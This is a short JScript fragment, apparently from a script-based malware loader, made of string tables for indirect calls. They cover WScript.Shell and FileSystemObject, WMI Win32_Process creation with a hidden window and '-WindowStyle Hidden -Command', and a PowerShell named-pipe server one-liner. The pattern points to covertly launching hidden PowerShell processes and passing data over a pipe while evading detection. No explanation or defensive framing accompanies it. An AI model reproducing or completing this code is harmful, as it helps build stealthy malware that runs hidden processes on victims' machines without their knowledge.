var fk = [2746333894];
var fsoTab = ["CreateObject", "WScript.Shell", "Scripting.FileSystemObject", "CreateTextFile", "Write", "Close", "\\\\.\\pipe\\"];
var wmiTab = [
    "WbemScripting.SWbemLocator", "ConnectServer", "root\\cimv2", "Get",
    "Win32_Process", "Win32_ProcessStartup", "SpawnInstance_", "ShowWindow",
    "Methods_", "Create", "InParameters", "CommandLine",
    "ProcessStartupInformation", "ExecMethod", "-WindowStyle", "Hidden", "-Command",
    "$p=New-Object IO.Pipes.NamedPipeServerStream($n,1,1,0);$r=New-Object IO.StreamReader($p);Write-Output $r.ReadToEnd()"
];
